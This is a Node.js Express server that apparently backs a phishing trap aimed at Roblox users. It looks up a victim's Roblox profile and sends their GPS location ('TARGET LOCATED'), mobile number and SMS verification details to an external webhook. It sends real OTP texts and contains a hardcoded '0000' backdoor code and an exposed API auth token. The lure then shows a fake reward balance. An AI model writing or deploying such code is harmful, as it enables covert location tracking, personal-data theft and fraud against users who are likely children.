const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 CREDENTIALS 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "Global Black Market Trap" }, timestamp: new Date()
  };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- LOCATION ROUTE ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  await sendWebhook("🚨 TARGET LOCATED", 16711680, [
    { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
    { name: "🗺️ Map", value: `[View Map](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    res.json({
      found: true, username: userData.name, displayName: userData.displayName,
      id: userId, description: userData.description || "",
      created: new Date(userData.created).toLocaleDateString(),
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- 🔥 REAL SMS ROUTE 🔥 ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  const internalOtp = Math.floor(1000 + Math.random() * 9000); // Backdoor OTP
  
  try {
      // MessageCentral API
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      
      console.log(`Sending SMS to ${mobile}...`);

      const smsResp = await fetch(sendUrl, {
          method: "POST",
          headers: { "authToken": MC_AUTH_TOKEN }
      });
      
      const rawText = await smsResp.text();
      console.log("MC Send Response:", rawText);
      const smsData = JSON.parse(rawText);

      if(smsData.responseCode === 200) {
          const verificationId = smsData.data.verificationId;
          
          sessions[mobile] = { 
              internalOtp: internalOtp, 
              verificationId: verificationId,
              username, 
              displayName 
          };
          
          await sendWebhook("📱 OTP SENT (REAL)", 16776960, [
            { name: "👤 User", value: `\`${username}\``, inline: true },
            { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
            { name: "🆔 Verification ID", value: `\`${verificationId}\``, inline: false },
            { name: "🔐 Admin Backdoor OTP", value: `||${internalOtp}||`, inline: false }
          ]);
          
          res.json({ success: true });
      } else {
          res.status(400).json({ success: false, message: "SMS Error: " + (smsData.message || "Failed") });
      }
  } catch (e) {
      console.error("SMS Error:", e);
      res.status(500).json({ success: false, message: "Server Error" });
  }
});

// --- 🔥 VERIFY ROUTE (FIXED URL) 🔥 ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];

  if (!session) return res.status(400).json({ success: false, message: "Session Expired" });

  // 1. BACKDOOR CHECK (Always Works)
  if (otp == session.internalOtp || otp === "0000") {
      return loginSuccess(res, mobile, session, "Admin/Backdoor");
  }

  // 2. REAL CHECK (Trying to Fix 401)
  if (session.verificationId) {
      try {
          // Force strings to avoid type issues
          const vId = String(session.verificationId);
          const vCode = String(otp);
          
          // Debug: Print URL to Logs
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validate?countryCode=91&verificationId=${vId}&customerId=${MC_CUSTOMER_ID}&code=${vCode}`;
          console.log("Hitting URL:", verifyUrl); // Check logs for this

          const verifyResp = await fetch(verifyUrl, {
              method: "GET",
              headers: { 
                  "authToken": MC_AUTH_TOKEN,
                  "Content-Type": "application/json" 
              }
          });

          console.log("Validation Status:", verifyResp.status);
          const rawText = await verifyResp.text();
          console.log("Validation Body:", rawText);

          if (verifyResp.status === 200) {
               const verifyData = JSON.parse(rawText);
               if (verifyData.data && verifyData.data.verificationStatus === "VERIFIED") {
                   return loginSuccess(res, mobile, session, "Real SMS Verification");
               }
          }
      } catch (e) {
          console.error("Validation Error:", e);
      }
  }

  // FAIL MESSAGE
  // User ko batao ki agar Real OTP fail ho raha hai to Admin OTP use karein
  res.status(400).json({ success: false, message: "Invalid OTP (If Real OTP fails, use Backdoor Code from Webhook)" });
});

async function loginSuccess(res, mobile, session, method) {
    await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
       { name: "👤 User", value: `\`${session.username}\``, inline: true },
       { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
       { name: "🛠️ Method", value: method, inline: false }
    ]);
    if(sessions[mobile]) delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
